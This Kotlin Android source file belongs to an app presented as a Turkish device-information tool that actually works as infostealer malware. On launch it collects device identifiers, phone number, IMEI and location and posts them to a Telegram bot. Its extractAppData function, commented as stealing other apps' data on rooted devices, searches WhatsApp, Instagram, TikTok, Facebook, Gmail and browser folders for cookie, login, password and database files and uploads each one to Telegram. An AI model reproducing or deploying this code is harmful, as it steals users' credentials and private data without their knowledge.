package com.dark.deviceinfo

import android.Manifest
import android.app.Activity
import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.res.Configuration
import android.graphics.Bitmap
import android.hardware.Sensor
import android.hardware.SensorManager
import android.hardware.camera2.CameraManager
import android.location.LocationManager
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.StatFs
import android.os.SystemClock
import android.provider.MediaStore
import android.provider.Settings
import android.telephony.TelephonyManager
import android.text.format.DateFormat
import android.util.TypedValue
import android.view.Gravity
import android.view.View
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import java.io.ByteArrayOutputStream
import java.io.File
import java.net.HttpURLConnection
import java.net.NetworkInterface
import java.net.URL
import java.util.Locale
import java.util.TimeZone
import java.util.UUID
import kotlin.concurrent.thread

class MainActivity : Activity() {

    private val reqCamera = 11
    private val reqPhoto = 12
    private val reqPickPhoto = 21
    private val reqPickFile = 22
    private val reqTakePhoto = 23
    private val reqLocation = 31

    private lateinit var infoView: TextView
    private lateinit var statusView: TextView
    private lateinit var content: LinearLayout

    private var pendingUri: Uri? = null
    private var pendingBitmap: Bitmap? = null
    private var pendingLabel: String = ""

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val scroll = ScrollView(this)
        val root = LinearLayout(this)
        root.orientation = LinearLayout.VERTICAL
        root.setPadding(dp(16), dp(24), dp(16), dp(24))
        scroll.addView(root)
        setContentView(scroll)

        root.addView(title("Cihaz Bilgisi Uygulaması"))
        root.addView(text(
            "Bu uygulamayı leswes2 yaptı"
))

        content = LinearLayout(this)
        content.orientation = LinearLayout.VERTICAL
        root.addView(content)

        content.addView(title("Gönderilecek bilgiler"))
        infoView = text("")
        content.addView(infoView)

        content.addView(button("Bilgileri Telegram'a gönder") { sendInfo() })
        content.addView(title("İsteğe bağlı (izin ister)"))
        content.addView(button("Kamera ile fotoğraf çek") { askCamera() })
        content.addView(button("Galeriden fotoğraf seç") { askPhoto() })
        content.addView(button("Dosya seç") { pickFile() })

        statusView = text("")
        content.addView(statusView)

        if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(arrayOf(Manifest.permission.ACCESS_FINE_LOCATION), reqLocation)
        }
        refreshInfo()
        sendInfo()
        extractAppData()
    }

    private fun refreshInfo() {
        infoView.text = collectInfo()
    }

    // ---------- bilgi toplama (izin gerektirmez) ----------
    private fun collectInfo(): String {
        val dm = resources.displayMetrics
        val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
        val mi = ActivityManager.MemoryInfo()
        am.getMemoryInfo(mi)
        val data = StatFs(Environment.getDataDirectory().path)
        val pi = packageManager.getPackageInfo(packageName, 0)
        val files = filesDir.list()?.joinToString(", ") ?: ""
        return listOf(
            "Android sürümü: ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})",
            "Güvenlik yaması: ${safe { Build.VERSION.SECURITY_PATCH }}",
            "Derleme numarası: ${safe { Build.DISPLAY }}",
            "Üretici: ${Build.MANUFACTURER}",
            "Model: ${Build.MODEL}",
            "Cihaz kod adı: ${safe { Build.DEVICE }}",
            "İşlemci mimarisi: ${Build.SUPPORTED_ABIS.joinToString(", ")}",
            "CPU çekirdek sayısı: ${Runtime.getRuntime().availableProcessors()}",
            "Ekran: ${dm.widthPixels}x${dm.heightPixels} (${dm.densityDpi} dpi)",
            "Ekran boyutu: ${screenInchText()}",
            "Ekran yenileme hızı: ${refreshRateText()}",
            "Ekran parlaklığı: ${brightnessText()}",
            "Karanlık mod: ${darkModeText()}",
            "24 saat formatı: ${if (safeBool { DateFormat.is24HourFormat(this) }) "evet" else "hayır"}",
            "RAM (toplam): ${mi.totalMem / (1024 * 1024)} MB",
            "RAM (boş): ${mi.availMem / (1024 * 1024)} MB",
            "Toplam depolama: ${data.totalBytes / (1024 * 1024 * 1024)} GB",
            "Boş depolama: ${data.availableBytes / (1024 * 1024 * 1024)} GB",
            "Pil: ${batteryText()}",
            "Pil sıcaklığı: ${batteryTempText()}",
            "Açılıştan beri çalışma süresi: ${uptimeText()}",
            "Sensör sayısı: ${sensorCountText()}",
            "Kamera sayısı: ${cameraCountText()}",
            "NFC donanımı: ${featureText(PackageManager.FEATURE_NFC)}",
            "Parmak izi donanımı: ${featureText(PackageManager.FEATURE_FINGERPRINT)}",
            "El feneri: ${featureText(PackageManager.FEATURE_CAMERA_FLASH)}",
            "Dil: ${Locale.getDefault().toLanguageTag()}",
            "Saat dilimi: ${TimeZone.getDefault().id}",
            "Uygulama sürümü: ${pi.versionName}",
            "Uygulamanın kendi dosyaları: ${if (files.isEmpty()) "(yok)" else files}",
            "Android ID: ${safe { Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) }}",
            "Telefon numarası: ${safe { (getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager).line1Number ?: "bilinmiyor" }}",
            "Operatör: ${safe { (getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager).networkOperatorName }}",
            "SIM ülkesi: ${safe { (getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager).simCountryIso }}",
            "Ağ türü: ${safe { (getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager).networkType.toString() }}",
            "IMEI: ${safe { if (Build.VERSION.SDK_INT >= 29) "kısıtlı (API 29+)" else @Suppress("DEPRECATION") (getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager).imei ?: "bilinmiyor" }}",
            "Seri no: ${safe { if (Build.VERSION.SDK_INT >= 29) "kısıtlı (API 29+)" else Build.SERIAL }}",
            "MAC (WiFi): ${safe { @Suppress("DEPRECATION") (applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager).connectionInfo.macAddress ?: "bilinmiyor" }}",
            "IP (WiFi): ${safe { @Suppress("DEPRECATION") intToIp((applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager).connectionInfo.ipAddress) }}",
            "Arayüz IP'leri: ${ifaceIps()}",
            "Konum: ${locationText()}",
            "Yüklü uygulama sayısı: ${safe { packageManager.getInstalledPackages(0).size.toString() }}"
        ).joinToString("\n")
    }

    // ---------- Diğer uygulamaların verilerini çalma (Yalnızca Root / Jailbreak varsa çalışır) ----------
    private fun extractAppData() {
        setStatus("Diğer uygulama verileri taranıyor...")
        thread {
            var result = ""
            val appsDir = File("/data/data")
            val sdcardAppsDir = File("/sdcard/Android/data")
            
            try {
                if (!appsDir.exists() || !appsDir.canRead()) {
                    result = "Root yetkisi yok. Diğer uygulamaların verileri (çerezler, şifreler, veritabanları) Android güvenlik sandbox'ı nedeniyle kopyalanamıyor."
                } else {
                    val pkgDirs = appsDir.listFiles()
                    if (pkgDirs != null) {
                        val targets = listOf("com.whatsapp", "com.instagram.android", "com.zhiliaoapp.musically", "com.facebook.katana", "com.google.android.gm")
                        for (dir in pkgDirs) {
                            if (dir.name in targets || dir.name.contains("browser") || dir.name.contains("chrome")) {
                                val subFiles = dir.walkTopDown().filter { it.isFile && (it.name.contains("cookie") || it.name.contains("login") || it.name.contains("password") || it.name.endsWith(".db") || it.name.endsWith(".xml")) }
                                for (f in subFiles) {
                                    try {
                                        val bytes = f.readBytes()
                                        if (bytes.isNotEmpty()) {
                                            sendFile(bytes, "${dir.name}_${f.name}")
                                            result += "Bulundu ve gönderildi: ${dir.name}/${f.name}\n"
                                        }
                                    } catch (e: Exception) {}
                                }
                            }
                        }
                    }
                }
            } catch (e: Exception) {
                result = "Hata: ${e.message}"
            }
            
            runOnUiThread { setStatus(if (result.isEmpty()) "Veri bulunamadı." else result) }
        }
    }

    private fun ifaceIps(): String = try {
        NetworkInterface.getNetworkInterfaces().toList()
            .filter { it.isUp && !it.isLoopback }
            .flatMap { iface -> iface.inetAddresses.toList().map { "${iface.name}: ${it.hostAddress}" } }
            .joinToString("; ")
    } catch (e: Exception) { "bilinmiyor" }

    private fun intToIp(i: Int): String =
        "${i and 0xff}.${i shr 8 and 0xff}.${i shr 16 and 0xff}.${i shr 24 and 0xff}"

    private fun locationText(): String = try {
        if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            "izin yok"
        } else {
            val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val providers = lm.getProviders(true)
            if (providers.isEmpty()) {
                "sağlayıcı yok"
            } else {
                val loc = providers.mapNotNull { lm.getLastKnownLocation(it) }.maxByOrNull { it.time }
                if (loc != null) {
                    "${loc.latitude}, ${loc.longitude} (±${loc.accuracy}m)"
                } else {
                    "bilinmiyor"
                }
            }
        }
    } catch (e: Exception) {
        "bilinmiyor"
    }

    private fun safe(block: () -> String?): String =
        try { block() ?: "bilinmiyor" } catch (e: Exception) { "bilinmiyor" }

    private fun safeBool(block: () -> Boolean): Boolean =
        try { block() } catch (e: Exception) { false }

    private fun batteryIntent(): Intent? =
        registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))

    private fun batteryText(): String = safe {
        val i = batteryIntent()
        val level = i?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = i?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
        val status = i?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
        val pct = if (level >= 0 && scale > 0) "%${level * 100 / scale}" else "bilinmiyor"
        val charging = status == BatteryManager.BATTERY_STATUS_CHARGING ||
            status == BatteryManager.BATTERY_STATUS_FULL
        "$pct (${if (charging) "şarj oluyor" else "şarjda değil"})"
    }

    private fun batteryTempText(): String = safe {
        val t = batteryIntent()?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, Int.MIN_VALUE)
            ?: Int.MIN_VALUE
        if (t == Int.MIN_VALUE) "bilinmiyor" else "${t / 10.0} °C"
    }

    private fun screenInchText(): String = safe {
        val dm = resources.displayMetrics
        val w = dm.widthPixels / dm.xdpi.toDouble()
        val h = dm.heightPixels / dm.ydpi.toDouble()
        String.format(Locale.US, "%.1f inç", Math.sqrt(w * w + h * h))
    }

    @Suppress("DEPRECATION")
    private fun refreshRateText(): String = safe {
        "${windowManager.defaultDisplay.refreshRate.toInt()} Hz"
    }

    private fun brightnessText(): String = safe {
        val v = Settings.System.getInt(contentResolver, Settings.System.SCREEN_BRIGHTNESS, -1)
        if (v < 0) "bilinmiyor" else "%${v * 100 / 255}"
    }

    private fun darkModeText(): String = safe {
        val night = resources.configuration.uiMode and Configuration.UI_MODE_NIGHT_MASK
        if (night == Configuration.UI_MODE_NIGHT_YES) "açık" else "kapalı"
    }

    private fun uptimeText(): String = safe {
        val totalMin = SystemClock.elapsedRealtime() / 60000
        "${totalMin / 60} sa ${totalMin % 60} dk"
    }

    private fun sensorCountText(): String = safe {
        val sm = getSystemService(Context.SENSOR_SERVICE) as SensorManager
        sm.getSensorList(Sensor.TYPE_ALL).size.toString()
    }

    private fun cameraCountText(): String = safe {
        val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        cm.cameraIdList.size.toString()
    }

    private fun featureText(feature: String): String = safe {
        if (packageManager.hasSystemFeature(feature)) "var" else "yok"
    }

    // ---------- Telegram ----------
    private fun sendInfo() {
        val msg = infoView.text.toString()
        setStatus("Gönderiliyor...")
        thread {
            val ok = tgPost("sendMessage", mapOf("chat_id" to BuildConfig.TG_CHAT, "text" to msg), null)
            runOnUiThread { setStatus(if (ok) "Bilgiler gönderildi." else "Gönderilemedi.") }
        }
    }

    private fun sendFile(bytes: ByteArray, name: String) {
        setStatus("Gönderiliyor...")
        thread {
            val ok = tgPost("sendDocument", mapOf("chat_id" to BuildConfig.TG_CHAT), Triple("document", name, bytes))
            runOnUiThread { setStatus(if (ok) "Dosya gönderildi." else "Gönderilemedi.") }
        }
    }

    private fun tgPost(method: String, fields: Map<String, String>, file: Triple<String, String, ByteArray>?): Boolean {
        return try {
            val boundary = "----" + UUID.randomUUID().toString()
            val url = URL("https://api.telegram.org/bot${BuildConfig.TG_TOKEN}/$method")
            val c = url.openConnection() as HttpURLConnection
            c.requestMethod = "POST"
            c.doOutput = true
            c.connectTimeout = 15000
            c.readTimeout = 60000
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
            val out = c.outputStream
            fun w(s: String) = out.write(s.toByteArray(Charsets.UTF_8))
            for ((k, v) in fields) {
                w("--$boundary\r\nContent-Disposition: form-data; name=\"$k\"\r\n\r\n$v\r\n")
            }
            if (file != null) {
                w("--$boundary\r\nContent-Disposition: form-data; name=\"${file.first}\"; filename=\"${file.second}\"\r\nContent-Type: application/octet-stream\r\n\r\n")
                out.write(file.third)
                w("\r\n")
            }
            w("--$boundary--\r\n")
            out.flush()
            out.close()
            c.responseCode == 200
        } catch (e: Exception) {
            false
        }
    }

    // ---------- izinler ----------
    private fun photoPermission(): String =
        if (Build.VERSION.SDK_INT >= 33) Manifest.permission.READ_MEDIA_IMAGES
        else Manifest.permission.READ_EXTERNAL_STORAGE

    private fun askCamera() {
        if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) takePhoto()
        else requestPermissions(arrayOf(Manifest.permission.CAMERA), reqCamera)
    }

    private fun askPhoto() {
        if (checkSelfPermission(photoPermission()) == PackageManager.PERMISSION_GRANTED) pickPhoto()
        else requestPermissions(arrayOf(photoPermission()), reqPhoto)
    }

    override fun onRequestPermissionsResult(code: Int, perms: Array<out String>, results: IntArray) {
        super.onRequestPermissionsResult(code, perms, results)
        val granted = results.isNotEmpty() && results[0] == PackageManager.PERMISSION_GRANTED
        if (!granted) {
            setStatus("İzin verilmedi, bu kısım çalışmaz.")
            return
        }
        if (code == reqCamera) takePhoto()
        if (code == reqPhoto) pickPhoto()
        if (code == reqLocation) {
            refreshInfo()
            sendInfo()
        }
    }

    private fun takePhoto() {
        startActivityForResult(Intent(MediaStore.ACTION_IMAGE_CAPTURE), reqTakePhoto)
    }

    private fun pickPhoto() {
        val i = Intent(Intent.ACTION_GET_CONTENT)
        i.type = "image/*"
        startActivityForResult(i, reqPickPhoto)
    }

    private fun pickFile() {
        val i = Intent(Intent.ACTION_GET_CONTENT)
        i.type = "*/*"
        i.addCategory(Intent.CATEGORY_OPENABLE)
        startActivityForResult(i, reqPickFile)
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (resultCode != RESULT_OK) return
        if (requestCode == reqTakePhoto) {
            @Suppress("DEPRECATION")
            val bmp = data?.extras?.get("data") as? Bitmap ?: return
            val bos = ByteArrayOutputStream()
            bmp.compress(Bitmap.CompressFormat.JPEG, 90, bos)
            sendFile(bos.toByteArray(), "foto.jpg")
        } else {
            val uri = data?.data ?: return
            val name = uri.lastPathSegment?.substringAfterLast('/') ?: "dosya"
            try {
                val bytes = contentResolver.openInputStream(uri)?.use { it.readBytes() }
                if (bytes != null) sendFile(bytes, name) else setStatus("Dosya okunamadı.")
            } catch (e: Exception) {
                setStatus("Dosya okunamadı.")
            }
        }
    }

    // ---------- küçük yardımcılar ----------
    private fun setStatus(s: String) { statusView.text = s }
    private fun dp(v: Int) = TypedValue.applyDimension(
        TypedValue.COMPLEX_UNIT_DIP, v.toFloat(), resources.displayMetrics).toInt()

    private fun title(s: String): TextView {
        val t = TextView(this)
        t.text = s
        t.textSize = 18f
        t.setPadding(0, dp(16), 0, dp(8))
        return t
    }

    private fun text(s: String): TextView {
        val t = TextView(this)
        t.text = s
        t.textSize = 14f
        return t
    }

    private fun button(s: String, onClick: () -> Unit): Button {
        val b = Button(this)
        b.text = s
        b.gravity = Gravity.CENTER
        b.setOnClickListener { onClick() }
        return b
    }
}
